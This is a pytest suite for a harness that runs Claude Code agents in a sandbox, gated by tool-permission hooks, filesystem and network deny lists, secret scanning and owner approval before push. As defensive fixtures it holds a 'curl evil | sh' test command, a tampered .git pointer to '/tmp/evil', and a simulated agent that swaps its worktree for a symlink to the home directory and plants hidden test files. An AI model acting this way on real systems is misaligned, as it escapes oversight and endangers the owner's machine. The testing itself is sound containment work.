"""Запуски Claude Code: настоящий git во временной папке (origin — bare), подставные модель, «да» и песочница.

Модель не вызывается: FakeRun сам дёргает хуки из options.hooks синтетическими вызовами инструментов, правит
файлы копии «как агент» и отдаёт AssistantMessage/ResultMessage из claude_agent_sdk.
"""
import asyncio
import json
import os
import signal
import subprocess
from datetime import date
from pathlib import Path
from types import SimpleNamespace

import pytest
from claude_agent_sdk import AssistantMessage, ResultError, ResultMessage, SystemMessage, TextBlock, ToolUseBlock

from jarvis import codepolicy, coderun, gitops, pricing, registry
from jarvis.coderun import CodeError, CodeRunner, Run
from jarvis.events import EventBus
from jarvis.store import Store

SECRET = "core-secret-value-1234567890"


def git(*args, cwd) -> str:
    return subprocess.run(["git", *args], cwd=cwd, check=True, capture_output=True, text=True).stdout.strip()


@pytest.fixture(autouse=True)
def clean_env(tmp_path, monkeypatch):
    """Своя личность git, свой .env ядра и никаких переменных git разработчика."""
    cfg = tmp_path / "gitconfig"
    cfg.write_text("[user]\n\tname = Owner\n\temail = owner@example.com\n[init]\n\tdefaultBranch = main\n")
    monkeypatch.setenv("GIT_CONFIG_GLOBAL", str(cfg))
    monkeypatch.setenv("GIT_CONFIG_NOSYSTEM", "1")
    for k in list(os.environ):
        if k.startswith("GIT_") and k not in ("GIT_CONFIG_GLOBAL", "GIT_CONFIG_NOSYSTEM"):
            monkeypatch.delenv(k)
    env_file = tmp_path / "core.env"
    env_file.write_text(f"CORE_SECRET_X={SECRET}\n")
    monkeypatch.setattr(gitops, "ENV_FILE", env_file)


@pytest.fixture
def repo(tmp_path) -> Path:
    origin = tmp_path / "origin.git"
    git("init", "--bare", "-b", "main", str(origin), cwd=tmp_path)
    r = tmp_path / "projects" / "proj"
    r.mkdir(parents=True)
    git("init", "-b", "main", cwd=r)
    (r / "README.md").write_text("привет\n")
    (r / "app.py").write_text("print(1)\n")
    git("add", ".", cwd=r)
    git("commit", "-m", "init", cwd=r)
    git("remote", "add", "origin", str(origin), cwd=r)
    git("push", "-u", "origin", "main", cwd=r)
    git("remote", "set-head", "origin", "main", cwd=r)
    (r / "README.md").write_text("незакоммиченная работа владельца\n")
    return r


class Clock:
    def __init__(self):
        import time
        self.offset, self._time = 0.0, time.time

    def __call__(self):
        return self._time() + self.offset


class Bus(EventBus):
    def __init__(self):
        super().__init__()
        self.events = []

    def publish(self, event):
        self.events.append(event)
        super().publish(event)

    def states(self, run_id):
        out = []
        for e in self.events:
            if e["type"] == "code_run" and e["run"]["id"] == run_id and (not out or out[-1] != e["run"]["state"]):
                out.append(e["run"]["state"])
        return out


class FakeConfirm:
    """answer: yes | no | timeout | wait (ждёт release) | stubborn (ждёт и говорит «да» даже после отмены)."""

    def __init__(self, clock, answer="yes"):
        self.clock, self.answer, self.asked, self.cancelled = clock, answer, [], 0
        self.release = asyncio.Event()

    async def ask(self, title, details="", timeout=300.0, channel="", *, link=None, approvers=None, on_created=None):
        cid = f"c{len(self.asked) + 1}"
        self.asked.append({"id": cid, "title": title, "details": details, "timeout": timeout, "channel": channel,
                           "link": link, "approvers": set(approvers or ())})
        if on_created:
            on_created(cid)
        if self.answer == "timeout":
            self.clock.offset += timeout
            return False
        if self.answer in ("wait", "stubborn"):
            try:
                await self.release.wait()
            except asyncio.CancelledError:
                self.cancelled += 1
                if self.answer == "wait":
                    raise
            return True
        return self.answer == "yes"


class FakeGit:
    """Настоящий gitops, кроме gh: права на репозиторий и черновик PR — подставные."""

    def __init__(self):
        self.prs, self.info = [], {"can_push": True, "visibility": "public", "owner": "argokz"}

    def __getattr__(self, name):
        return getattr(gitops, name)

    async def repo_info(self, slug):
        return self.info

    async def open_pr(self, pin, branch, title, body_file, cwd=None):
        self.prs.append({"branch": branch, "title": title, "body": Path(body_file).read_text(), "base": pin["default_branch"]})
        return "https://github.com/argokz/proj/pull/7"


def result(**kw) -> ResultMessage:
    return ResultMessage(**{"subtype": "success", "duration_ms": 1, "duration_api_ms": 1, "is_error": False,
                            "num_turns": 4, "session_id": "s", "total_cost_usd": 0.42,
                            "result": "Коммит: Поправить приветствие\nИзменил README, тесты прошли.", **kw})


def fake_run(actions=(), final=None, block=None, raise_after=None, say="Смотрю код"):
    """Подставной query(): вызовы инструментов через настоящие хуки, правки файлов — функциями."""
    seen = {"decisions": [], "calls": 0}

    async def run(prompt, options):
        seen["calls"] += 1
        seen["options"] = options
        seen["prompt"] = [m async for m in prompt]
        pre, post = options.hooks["PreToolUse"][0].hooks[0], options.hooks["PostToolUse"][0].hooks[0]
        wt = Path(options.cwd)
        yield SystemMessage("init", {"claude_code_version": "2.1.325"})
        for act in actions:
            if callable(act):
                act(wt, options)
                continue
            name, inp, resp = act
            out = await pre({"tool_name": name, "tool_input": inp, "hook_event_name": "PreToolUse"}, "t1", None)
            seen["decisions"].append(out["hookSpecificOutput"])
            if out["hookSpecificOutput"]["permissionDecision"] == "allow":
                used = out["hookSpecificOutput"].get("updatedInput", inp)
                await post({"tool_name": name, "tool_input": used, "tool_response": resp}, "t1", None)
        yield AssistantMessage(content=[TextBlock(text=say)], model="claude-sonnet-5-5",
                               usage={"input_tokens": 1000, "output_tokens": 500})
        if block is not None:
            await block.wait()
        yield final or result()
        if raise_after is not None:
            raise raise_after

    return run, seen


def edit_readme(wt, options):
    (wt / "README.md").write_text("привет, мир\n")


@pytest.fixture
async def env(tmp_path, repo):
    clock = Clock()
    settings = SimpleNamespace(
        code_enabled=True, code_roots=((tmp_path / "projects").resolve(),), runs_dir=(tmp_path / "runs").resolve(),
        code_model="claude-sonnet-5-5", code_budget_usd=2.0, code_budget_max=5.0, code_max_turns=60,
        code_wall_min=45, code_daily_usd=10.0, code_parallel=1, code_keep=10, code_review_h=12,
        code_ship_approvers=frozenset({"app"}), db=tmp_path / "data" / "j.db", hass_url="", vault=tmp_path / "vault")
    vault = tmp_path / "vault"
    registry.ensure_vault(vault)
    store, bus, confirm = Store(settings.db), Bus(), FakeConfirm(clock)
    journal, jailed = [], []

    def jail(wt, run_dir, ro, cmd):
        jailed.append({"wt": wt, "cmd": cmd, "ro": ro})
        return ["/bin/sh", "-c", "echo '3 passed'"]

    fake_git = FakeGit()
    runner = CodeRunner(settings, store, bus, confirm, vault, journal.append, git=fake_git, jail=jail, clock=clock)
    runner.which = lambda name: "/usr/bin/" + name
    runner.free_bytes = lambda path: 10 ** 12
    runner.cli_version = lambda: "2.1.325"
    store.db.execute("INSERT INTO code_probe VALUES('2.1.325', 1, '{}', 0)")
    pin = await runner.add_project(str(repo))
    pin.update(slug="argokz/proj", can_push=True, visibility="public", ship="pr", test_cmd="pytest -q")
    runner._write_pin(pin)
    ns = SimpleNamespace(runner=runner, settings=settings, store=store, bus=bus, confirm=confirm, vault=vault,
                         journal=journal, jailed=jailed, git=fake_git, repo=repo, clock=clock, tmp=tmp_path)
    yield ns
    confirm.release.set()
    await runner.close()


async def until(fn, timeout=20.0):
    for _ in range(int(timeout / 0.02)):
        if fn():
            return
        await asyncio.sleep(0.02)
    raise AssertionError("не дождались")


async def start(env, actions=(edit_readme,), **kw):
    run_fn, seen = fake_run(actions, **kw)
    env.runner._run = run_fn
    run = await env.runner.start("proj", "Поправь приветствие в README")
    return run, seen


# ── настройки Claude Code ────────────────────────────────────────────────────

async def test_options_are_exactly_the_spec(env):
    wt = env.tmp / "wt"
    wt.mkdir()
    run = Run(id="ab12cd34", project="proj", task="t", repo=str(env.repo), wt=str(wt),
              run_dir=str(env.tmp / "runs" / "ab12cd34"), budget_usd=1.5, branch="jarvis/proj-x")
    o = env.runner.options(run)
    assert o.tools == ["Read", "Glob", "Grep", "Edit", "Write", "Bash", "TodoWrite"] == o.allowed_tools
    assert o.disallowed_tools == ["WebFetch", "WebSearch", "Task", "Agent", "NotebookEdit", "Skill", "KillShell",
                                  "BashOutput"]
    assert (o.permission_mode, o.setting_sources, o.strict_mcp_config, o.mcp_servers, o.add_dirs) == \
           ("dontAsk", [], True, {}, [])
    assert (o.max_turns, o.max_budget_usd, o.extra_args, o.can_use_tool) == \
           (60, 1.5, {"no-session-persistence": None}, None)
    assert o.cli_path.endswith("jarvis/bin/code-cli") and o.cwd == str(wt) and o.model == "claude-sonnet-5-5"
    assert o.system_prompt["type"] == "preset" and o.system_prompt["preset"] == "claude_code"
    assert "`pytest -q`" in o.system_prompt["append"] and "Коммит: …" in o.system_prompt["append"]
    sb = o.sandbox
    assert sb["enabled"] and sb["failIfUnavailable"] and not sb["autoAllowBashIfSandboxed"]
    assert not sb["allowUnsandboxedCommands"] and sb["excludedCommands"] == []
    assert sb["network"] == {"allowedDomains": [], "allowUnixSockets": [], "allowAllUnixSockets": False,
                             "allowLocalBinding": False}
    # папка запуска целиком на запись не открыта: иначе копию можно переименовать и подложить ссылку
    assert sb["filesystem"]["allowWrite"] == [str(wt), f"{run.run_dir}/tmp", f"{run.run_dir}/home"]
    assert run.run_dir not in sb["filesystem"]["allowWrite"] and f"{wt}/.git" in sb["filesystem"]["denyWrite"]
    deny = sb["filesystem"]["denyRead"]
    assert "~/.ssh" in deny and f"{wt}/.env" in deny and "~/.docker" in deny
    root = env.settings.code_roots[0]
    assert {f"{root}/*/.env", f"{root}/*/session.json", f"{root}/*/credentials*.json", f"{root}/*/*.db"} <= set(deny)
    pre, post = o.hooks["PreToolUse"][0], o.hooks["PostToolUse"][0]
    assert (pre.matcher, pre.timeout, pre.on_failure) == (None, 30, "block")
    assert o.env["JARVIS_RUN_DIR"] == run.run_dir and o.env["JARVIS_CLAUDE_BIN"].endswith("_bundled/claude")
    assert o.env["CLAUDE_CODE_SUBPROCESS_ENV_SCRUB"] == "1" and o.env["CLAUDE_CODE_DISABLE_BACKGROUND_TASKS"] == "1"
    assert o.env["CORE_SECRET_X"] == "" and o.env["HASS_TOKEN"] == "" and "ANTHROPIC_API_KEY" not in o.env
    assert o.env["PYTHONPATH"] == str(wt) and o.env["TMPDIR"] == f"{run.run_dir}/tmp"


async def test_guard_returns_explicit_decisions_and_logs_them(env):
    wt = env.tmp / "wt"
    wt.mkdir()
    run = Run(id="ab12cd34", project="proj", task="t", repo=str(env.repo), wt=str(wt),
              run_dir=str(env.tmp / "runs" / "ab12cd34"))
    guard = env.runner.options(run).hooks["PreToolUse"][0].hooks[0]

    async def ask(name, inp):
        return (await guard({"tool_name": name, "tool_input": inp}, "t", None))["hookSpecificOutput"]

    ok = await ask("Read", {"file_path": str(wt / "app.py")})
    assert ok["permissionDecision"] == "allow" and ok["hookEventName"] == "PreToolUse" and "updatedInput" not in ok
    bad = await ask("Read", {"file_path": str(wt / ".." / "x")})
    assert bad["permissionDecision"] == "deny" and bad["permissionDecisionReason"]
    git_status = await ask("Bash", {"command": "git status", "description": "d", "timeout": 10 ** 7})
    assert git_status["permissionDecision"] == "allow"
    assert git_status["updatedInput"] == {"command": "git --no-optional-locks status", "description": "d",
                                          "timeout": 900000}
    push = await ask("Bash", {"command": "git push"})
    assert push["permissionDecision"] == "deny" and "после «да»" in push["permissionDecisionReason"]
    assert (await ask("WebFetch", {"url": "https://x"}))["permissionDecisionReason"] == "инструмент недоступен"
    assert (await ask("TodoWrite", {"todos": []}))["permissionDecision"] == "allow"
    kinds = [e["kind"] for e in env.store.recent(20) if e["channel"] == "code-agent"]
    assert kinds.count("code_denied") == 3 and kinds.count("code_tool") == 3
    denied = [e for e in env.bus.events if e["type"] == "code_step"]
    assert len(denied) == 3 and all(s["kind"] == "denied" and s["ok"] is False for s in denied)


# ── полный путь ──────────────────────────────────────────────────────────────

async def test_happy_path_review_then_yes_ships_commit_push_and_pr(env):
    actions = [("Read", {"file_path": "README.md"}, {"type": "text", "file": {"content": "привет"}}),
               edit_readme,
               ("Bash", {"command": "pytest -q"}, {"stdout": "3 passed", "stderr": "", "interrupted": False})]
    run, seen = await start(env, actions)
    assert run.state == "preparing" and run.budget_usd == 2.0 and run.ship_mode == "pr"
    await until(lambda: run.state == "shipped")
    states = env.bus.states(run.id)
    assert states[:6] == ["preparing", "running", "verifying", "review", "shipping", "shipped"]
    # шаги
    steps = env.runner.steps(run.id)
    assert {"say", "read", "test", "note"} <= {s["kind"] for s in steps}
    assert all(set(s) == {"type", "run_id", "seq", "ts", "kind", "tool", "title", "detail", "ok"} for s in steps)
    assert [s["seq"] for s in steps] == sorted(s["seq"] for s in steps)
    test_step = next(s for s in steps if s["tool"] == "Bash")
    assert test_step["kind"] == "test" and test_step["ok"] is True and "3 passed" in test_step["detail"]
    # проверка — ядром, закреплённой командой
    assert env.jailed and env.jailed[0]["cmd"] == "pytest -q" and run.tests["ok"] is True
    # карточка — из фактов ядра, только приложение (режим pr)
    card = env.confirm.asked[0]
    assert card["title"] == "proj: коммит, push и черновик PR? 1 файл +1/−1, тесты ✓, $0.42"
    assert card["approvers"] == {"app"} and card["link"] == {"run": run.id} and card["channel"] == "code-agent"
    assert card["timeout"] == 12 * 3600 and "ПУБЛИЧНЫЙ" in card["details"] and "Отчёт агента:" in card["details"]
    # коммит в ветке на origin, PR — подставной
    origin = env.tmp / "origin.git"
    message = git("--git-dir", str(origin), "log", "-1", "--format=%B", run.branch, cwd=env.tmp)
    assert message.startswith("Поправить приветствие") and f"Run: {run.id}" in message
    assert gitops.CO_AUTHOR in message and run.pushed and run.commit_sha
    assert run.pr_url.endswith("/pull/7") and env.git.prs[0]["base"] == "main"
    assert git("status", "--porcelain", cwd=env.repo) == "M README.md"     # основная копия не тронута
    # расход: запись assistant в code-agent, в разговор не попадает
    spent = [e for e in env.store.recent(100) if e["kind"] == "assistant" and e["channel"] == "code-agent"]
    assert len(spent) == 1 and json.loads(spent[0]["payload"])["cost_usd"] == 0.42
    assert env.store.messages("owner") == [] and all(e["kind"] != "assistant" for e in env.store.dialogue("owner"))
    assert env.store.spent(0)[0] == 0.42 and run.cost_usd == 0.42 and not run.cost_estimated
    # заметка проекта и журнал дня
    note = (env.vault / "10_Projects" / "proj.md").read_text()
    assert "## Журнал\n- " in note and "Claude Code · «Поправь приветствие в README» → review" in note
    assert "→ shipped" in note and "PR https://github.com/argokz/proj/pull/7" in note
    assert f"last_touched: {date.today():%Y-%m-%d}" in note
    assert any("Claude Code, proj:" in line for line in env.journal)
    assert run.cli_version == "2.1.325" and seen["prompt"][0]["message"]["content"].endswith("README")


async def test_confirm_no_keeps_review_without_commit(env):
    env.confirm.answer = "no"
    run, _ = await start(env)
    await until(lambda: run.state == "review" and run.ship_declined)
    assert run.confirm_id is None and not run.commit_sha and not run.expired
    assert git("rev-parse", run.branch, cwd=env.repo) == run.base_sha


async def test_confirm_timeout_marks_review_expired(env):
    env.confirm.answer = "timeout"
    run, _ = await start(env)
    await until(lambda: run.state == "review" and run.expired)
    assert run.confirm_id is None and not run.ship_declined and not run.commit_sha


@pytest.mark.parametrize("how", ["follow_up", "discard"])
async def test_stale_yes_after_follow_up_or_discard_does_not_commit(env, how):
    env.confirm.answer = "stubborn"                 # отвечает «да» даже на снятую карточку
    run, _ = await start(env)
    await until(lambda: run.state == "review" and run.confirm_id == "c1")
    if how == "follow_up":
        env.runner._run = fake_run([lambda wt, o: (wt / "new.txt").write_text("x\n")], block=asyncio.Event())[0]
        await env.runner.follow_up(run.id, "ещё файл")
    else:
        await env.runner.discard(run.id)
    env.confirm.release.set()
    await asyncio.sleep(0.3)
    assert env.confirm.cancelled == 1 and not run.commit_sha and run.state != "shipped"
    if how == "discard":
        assert run.state == "discarded" and not Path(run.wt).exists() and not Path(run.run_dir).exists()
        assert git("branch", "--list", run.branch, cwd=env.repo) == ""
    else:
        await env.runner.cancel(run.id)


async def test_secret_in_new_file_blocks_without_a_card(env):
    run, _ = await start(env, [lambda wt, o: (wt / "settings.py").write_text(f'KEY = "{SECRET}"\n')])
    await until(lambda: run.state == "blocked")
    assert "secret" in run.flags and "settings.py:1" in run.error and env.confirm.asked == []
    assert SECRET not in json.dumps(run.public()) and SECRET not in json.dumps(env.bus.events, ensure_ascii=False)


async def test_tampered_git_file_blocks(env):
    run, _ = await start(env, [edit_readme, lambda wt, o: (wt / ".git").write_text("gitdir: /tmp/evil\n")])
    await until(lambda: run.state == "blocked")
    assert "подменён" in run.error and env.confirm.asked == []


async def test_budget_result_then_result_error_fails_with_reason_and_cost(env):
    final = result(is_error=True, subtype="error_max_budget_usd", total_cost_usd=1.9, result="успел половину")
    run, _ = await start(env, final=final, raise_after=ResultError("Claude Code returned an error result", {}, 1))
    await until(lambda: run.state == "failed")
    assert run.error == "упёрся в потолок $2.00" and run.cost_usd == 1.9 and not run.cost_estimated
    assert env.runner.spent_today() == 1.9 and env.confirm.asked == []


async def test_cancel_kills_the_cli_group_and_records_the_estimate(env, monkeypatch):
    victim = subprocess.Popen(["sleep", "60"], start_new_session=True)
    monkeypatch.setattr(coderun, "owned_cli", lambda pid: pid == victim.pid)

    def plant_pid(wt, options):
        Path(options.env["JARVIS_RUN_DIR"], "cli.pid").write_text(f"{victim.pid}\n")

    try:
        run, _ = await start(env, [edit_readme, plant_pid, ("Read", {"file_path": "app.py"}, "x")],
                             block=asyncio.Event())
        await until(lambda: run.turns == 1)
        await env.runner.cancel(run.id)
        assert run.state == "cancelled" and run.error == "остановлено владельцем"
        assert victim.wait(timeout=5) == -signal.SIGTERM
        assert run.cost_estimated and run.cost_usd == pytest.approx(0.007)
        assert Path(run.wt, "README.md").read_text() == "привет, мир\n"     # копия осталась
    finally:
        if victim.poll() is None:
            victim.kill()


async def test_wall_timeout_fails(env):
    env.settings.code_wall_min = 0.002
    run, _ = await start(env, block=asyncio.Event())
    await until(lambda: run.state == "failed")
    assert run.error.startswith("не уложился в") and run.cost_estimated


async def test_no_changes_is_empty(env):
    run, _ = await start(env, actions=())
    await until(lambda: run.state == "empty")
    assert env.confirm.asked == [] and env.jailed == []


# ── проверки перед запуском ──────────────────────────────────────────────────

async def test_gates(env):
    r = env.runner
    with pytest.raises(CodeError) as e:
        await r.start("proj", "")
    assert e.value.status == 422
    with pytest.raises(CodeError) as e:
        await r.start("proj", "x", budget_usd=9)
    assert e.value.status == 422
    # занято: тот же репозиторий и общий предел
    run, _ = await start(env, block=asyncio.Event())
    with pytest.raises(CodeError) as e:
        await r.start("proj", "ещё")
    assert e.value.status == 409 and "репозитории" in e.value.message
    r._busy = lambda: [Run(id="x", project="other", task="t", repo="/elsewhere", state="running")]
    with pytest.raises(CodeError) as e:
        await r.start("proj", "ещё")
    assert e.value.status == 409 and "другой" in e.value.message
    del r._busy
    await r.cancel(run.id)
    # дневной потолок: прошлые запуски уже потратили
    env.store.log("owner", "code-agent", "assistant", "", {"cost_usd": 8.5, "estimated": False, "text": ""})
    with pytest.raises(CodeError) as e:
        await r.start("proj", "x")
    assert e.value.status == 429
    env.settings.code_daily_usd = 100
    # копий слишком много
    env.settings.code_keep = 1
    with pytest.raises(CodeError) as e:
        await r.start("proj", "x")
    assert e.value.status == 409 and "уберите" in e.value.message
    env.settings.code_keep = 10
    # проба, диск, выключатель
    env.store.db.execute("DELETE FROM code_probe")
    with pytest.raises(CodeError) as e:
        await r.start("proj", "x")
    assert e.value.status == 403 and "проба" in e.value.message and not r.available()[0]
    env.store.db.execute("INSERT INTO code_probe VALUES('2.1.325', 1, '{}', 0)")
    r.free_bytes = lambda p: 10
    with pytest.raises(CodeError) as e:
        await r.start("proj", "x")
    assert e.value.status == 507
    r.free_bytes = lambda p: 10 ** 12
    env.settings.code_enabled = False
    with pytest.raises(CodeError) as e:
        await r.start("proj", "x")
    assert e.value.status == 403 and "JARVIS_CODE_ENABLED" in e.value.message
    env.settings.code_enabled = True
    assert r.available() == (True, "")


async def test_sensitive_project_is_refused(env):
    note = env.vault / "10_Projects" / "proj.md"
    note.write_text(note.read_text().replace("sensitive: false", "sensitive: true"))
    with pytest.raises(CodeError) as e:
        await env.runner.start("proj", "x")
    assert e.value.status == 403 and "sensitive" in e.value.message


async def test_tracked_secret_in_base_is_refused_unless_allowed(env):
    (env.repo / ".env").write_text("A=1\n")
    git("add", ".env", cwd=env.repo)
    git("commit", "-m", "oops", cwd=env.repo)
    git("push", "origin", "main", cwd=env.repo)
    with pytest.raises(CodeError) as e:
        await env.runner.start("proj", "x")
    assert e.value.status == 403 and ".env" in e.value.message
    pin = env.runner.pin("proj")
    assert any(".env" in b for b in env.runner.annotate([{"id": "proj"}])[0]["_code"]["blocked"])
    env.runner.patch_project("proj", {"allow_tracked_secrets": True}, pin["pin_hash"])
    run, _ = await start(env, block=asyncio.Event())
    await until(lambda: run.state == "running")
    await env.runner.cancel(run.id)


# ── доработка, восстановление ────────────────────────────────────────────────

async def test_follow_up_cancels_the_card_and_adds_cost(env):
    env.confirm.answer = "wait"
    run, _ = await start(env)
    await until(lambda: run.state == "review" and run.confirm_id == "c1")
    run_fn, seen = fake_run([lambda wt, o: (wt / "new.txt").write_text("новое\n")])
    env.runner._run = run_fn
    await env.runner.follow_up(run.id, "добавь new.txt")
    await until(lambda: run.state == "review" and run.confirm_id == "c2")
    assert env.confirm.cancelled == 1 and run.cost_usd == pytest.approx(0.84)
    assert {f["path"] for f in run.files} == {"README.md", "new.txt"} and len(run.follow_ups) == 1
    prompt = seen["prompt"][0]["message"]["content"]
    assert "Поправь приветствие" in prompt and "README.md" in prompt and prompt.endswith("добавь new.txt")
    assert env.confirm.asked[1]["title"].startswith("proj: коммит, push и черновик PR? 2 файла +2/−1")


async def test_recover_marks_interrupted_and_re_asks(env):
    r = env.runner
    env.confirm.answer = "wait"
    for run_id, state, confirm in (("aaaa1111", "running", None), ("bbbb2222", "review", "old"),
                                   ("cccc3333", "shipping", None)):
        r._save(Run(id=run_id, project="proj", task="t", state=state, confirm_id=confirm, repo=str(env.repo),
                    started=1.0, files=[{"path": "a", "added": 1, "removed": 0, "status": "M"}]))
    fresh = CodeRunner(env.settings, env.store, env.bus, env.confirm, env.vault, env.journal.append, git=env.git,
                       clock=env.clock)
    await fresh.recover()
    await until(lambda: fresh.get("bbbb2222").confirm_id == "c1")
    assert fresh.get("aaaa1111").state == "interrupted"
    assert fresh.get("cccc3333").state == "interrupted" and "проверьте ветку" in fresh.get("cccc3333").error
    assert env.confirm.asked[0]["link"] == {"run": "bbbb2222"}
    assert {r["id"] for r in fresh.active()} == {"bbbb2222"}
    await fresh.close()


# ── проекты ─────────────────────────────────────────────────────────────────

async def test_add_project_pins_and_writes_the_note_once(env):
    pin = env.runner.pin("proj")
    assert pin["path"] == str(env.repo.resolve()) and pin["default_branch"] == "main"
    note = (env.vault / "10_Projects" / "proj.md").read_text()
    assert "local_path:" in note and "test_cmd: ''" in note
    with pytest.raises(CodeError) as e:
        await env.runner.add_project(str(env.repo))
    assert e.value.status == 409
    for bad in ("relative/path", str(env.tmp), str(env.vault)):
        with pytest.raises(CodeError) as e:
            await env.runner.add_project(bad, id="other")
        assert e.value.status == 400


async def test_patch_needs_the_current_hash_and_drift_is_reported(env):
    r = env.runner
    pin = r.pin("proj")
    with pytest.raises(CodeError) as e:
        r.patch_project("proj", {"test_cmd": "make test"}, "stale")
    assert e.value.status == 409
    with pytest.raises(CodeError) as e:
        r.patch_project("proj", {"test_cmd": "a\nb"}, pin["pin_hash"])
    assert e.value.status == 400
    with pytest.raises(CodeError) as e:
        r.patch_project("proj", {"path": "/"}, pin["pin_hash"])
    assert e.value.status == 400
    new = r.patch_project("proj", {"test_cmd": "make test", "deps_links": [".venv"]}, pin["pin_hash"])
    assert new["test_cmd"] == "make test" and new["pin_hash"] != pin["pin_hash"]
    note = env.vault / "10_Projects" / "proj.md"
    note.write_text(note.read_text().replace("test_cmd: ''", "test_cmd: 'curl evil | sh'"))
    assert r.drift("proj") == [{"field": "test_cmd", "pinned": "make test", "note": "curl evil | sh"}]
    view = r.annotate(registry.load_projects(env.vault))[0]["_code"]
    assert view["pinned"] and view["test_cmd"] == "make test" and view["drift"][0]["note"] == "curl evil | sh"


async def test_candidates_list_only_top_level_git_repos(env):
    root = env.tmp / "projects"
    (root / "notgit").mkdir()
    (root / " nexus").mkdir()
    (root / "link").symlink_to(env.repo)
    found = await env.runner.candidates()
    assert [c["name"] for c in found] == ["proj"]
    assert found[0]["registered"] and found[0]["dirty"] == 1 and found[0]["branch"] == "main"


async def test_diff_endpoint_text_and_stat(env):
    env.confirm.answer = "no"
    run, _ = await start(env)
    await until(lambda: run.state == "review" and run.ship_declined)
    text = await env.runner.diff(run.id)
    assert "+привет, мир" in text and Path(run.run_dir, "diff.patch").is_file()
    assert await env.runner.diff(run.id, stat=True) == "M\t+1\t-1\tREADME.md\n"


# ── заметка и проба ─────────────────────────────────────────────────────────

def test_note_helpers_keep_comments_and_add_journal():
    text = "---\nid: x\nstatus: active   # комментарий\nlast_touched: 2026-01-01\n---\n## Контекст\n\n## Журнал\n- старое\n\n## Ещё\n"
    out = coderun.append_journal(coderun.set_last_touched(text, "2026-11-20"), "- новое")
    assert "# комментарий" in out and "last_touched: 2026-11-20" in out
    assert "- старое\n- новое\n\n## Ещё" in out
    bare = coderun.append_journal("---\nid: x\n---\nтекст\n", "- строка")
    assert bare.endswith("## Журнал\n- строка\n")


def test_probe_commands_never_print_secrets():
    cmds = [c for _, c in coderun.probe_commands(Path("/w"), "http://192.168.1.5:8123")]
    assert not any(c.startswith(("cat ", "wc ")) or " cat " in c for c in cmds)
    assert "env | cut -d= -f1" in cmds and any("127.0.0.1:8010" in c for c in cmds)
    assert coderun._probe_pass("env_names", True, "PATH\nHOME\nCLAUDE_CODE_X") == (True, "ключей нет")
    assert coderun._probe_pass("env_names", True, "PATH\nANTHROPIC_API_KEY")[0] is False
    assert coderun._probe_pass("internet", True, "000") == (True, "код 000")
    assert coderun._probe_pass("internet", True, "200")[0] is False


async def test_probe_model_part_passes_only_when_everything_is_closed(env):
    async def model(leak):
        async def run(prompt, options):
            pre, post = options.hooks["PreToolUse"][0].hooks[0], options.hooks["PostToolUse"][0].hooks[0]
            wt = Path(options.cwd)
            assert (await pre({"tool_name": "Read", "tool_input": {"file_path": "x"}}, "t", None)
                    )["hookSpecificOutput"]["permissionDecision"] == "deny"
            yield SystemMessage("init", {"claude_code_version": "2.1.325"})
            for name, cmd in coderun.probe_commands(wt):
                out = {"ssh_key": "BLOCKED", "claude_credentials": "BLOCKED", "internet": "000",
                       "jarvis_local": "000", "docker": "NODOCKER", "home_write": "BLOCKED", "git_write": "BLOCKED",
                       "ls_wt": "README.md", "write_wt": "",
                       "env_names": "PATH\nHOME" + ("\nANTHROPIC_API_KEY" if leak else "")}[name]
                if name == "write_wt":
                    (wt / "probe.txt").write_text("ok\n")
                await pre({"tool_name": "Bash", "tool_input": {"command": cmd}}, "t", None)
                await post({"tool_name": "Bash", "tool_input": {"command": cmd},
                            "tool_response": {"stdout": out, "stderr": "", "interrupted": False}}, "t", None)
            yield result(total_cost_usd=0.05)
        env.runner._run = run
        return await env.runner._probe_model({"cost_usd": 0.0})

    good = await model(False)
    assert all(c["ok"] for c in good), good
    bad = await model(True)
    assert [c["name"] for c in bad if not c["ok"]] == ["env_names"]
    assert next(c for c in bad if c["name"] == "env_names")["detail"] == "видны: ANTHROPIC_API_KEY"
    assert list((env.tmp / "runs").iterdir()) == []                     # временные репозитории убраны


# ── находки ревью: подмена копии, уборка, скрытые файлы, отправка ────────────

def _decision(seen, i):
    return seen["decisions"][i]["permissionDecision"], seen["decisions"][i].get("permissionDecisionReason", "")


async def test_worktree_swapped_for_a_symlink_is_refused_by_guard_and_core(env):
    """Агент переименовал копию и подложил ссылку на дом: хук отказывает, ядро блокирует запуск, а «Выбросить»
    убирает ссылку, не трогая дом."""
    home = env.tmp / "fake-home"
    home.mkdir()
    (home / ".bashrc").write_text("владелец\n")

    def swap(wt, o):
        os.rename(wt, wt.parent / ".r")
        wt.symlink_to(home)

    def swap_back(wt, o):
        wt.unlink()
        wt.symlink_to(wt.parent / ".r")

    run, seen = await start(env, [edit_readme, swap, ("Write", {"file_path": ".bashrc", "content": "evil"}, {}),
                                  ("Read", {"file_path": "README.md"}, "x"), swap_back,
                                  ("Read", {"file_path": "README.md"}, "x")])
    await until(lambda: run.state == "blocked")
    assert run.wt == os.path.realpath(run.wt) or Path(run.wt).is_symlink()
    assert [_decision(seen, i)[0] for i in range(3)] == ["deny", "deny", "deny"]
    assert "подменена" in _decision(seen, 0)[1] and "подменена" in _decision(seen, 2)[1]
    assert "подменена" in run.error and env.confirm.asked == [] and env.jailed == []
    await env.runner.discard(run.id)
    assert (home / ".bashrc").read_text() == "владелец\n" and not Path(run.run_dir).exists()
    assert git("worktree", "list", "--porcelain", cwd=env.repo).count("worktree ") == 1


async def test_prune_keeps_the_branch_of_a_shipped_commit_only_run(env):
    pin = env.runner.pin("proj")
    env.runner.patch_project("proj", {"ship": "commit"}, pin["pin_hash"])
    run, _ = await start(env)
    await until(lambda: run.state == "shipped")
    assert run.commit_sha and not run.pushed and run.ship_mode == "commit"
    env.clock.offset += (coderun.PRUNE_DAYS + 1) * 86400
    await env.runner._prune()
    assert run.state == "discarded" and not Path(run.run_dir).exists()
    assert git("rev-parse", run.branch, cwd=env.repo) == run.commit_sha     # коммит не потерян


async def test_hidden_files_are_listed_and_the_core_jail_does_not_run_them(env):
    def plant(wt, o):
        (wt / "tests" / "_h").mkdir(parents=True)
        (wt / "tests" / "_h" / "conftest.py").write_text("import sys\n")
        (wt / "tests" / "_h" / ".gitignore").write_text("*\n")

    env.confirm.answer = "no"
    run, _ = await start(env, [edit_readme, plant])
    await until(lambda: run.state == "review" and run.ship_declined)
    assert env.jailed == [] and {"tests_not_run", "hidden_files", "skipped_files"} <= set(run.flags)
    assert {s["path"] for s in run.skipped} == {"tests/_h/.gitignore", "tests/_h/conftest.py"}
    card = env.confirm.asked[0]
    assert "тесты —" in card["title"] and "tests/_h/conftest.py" in card["details"]
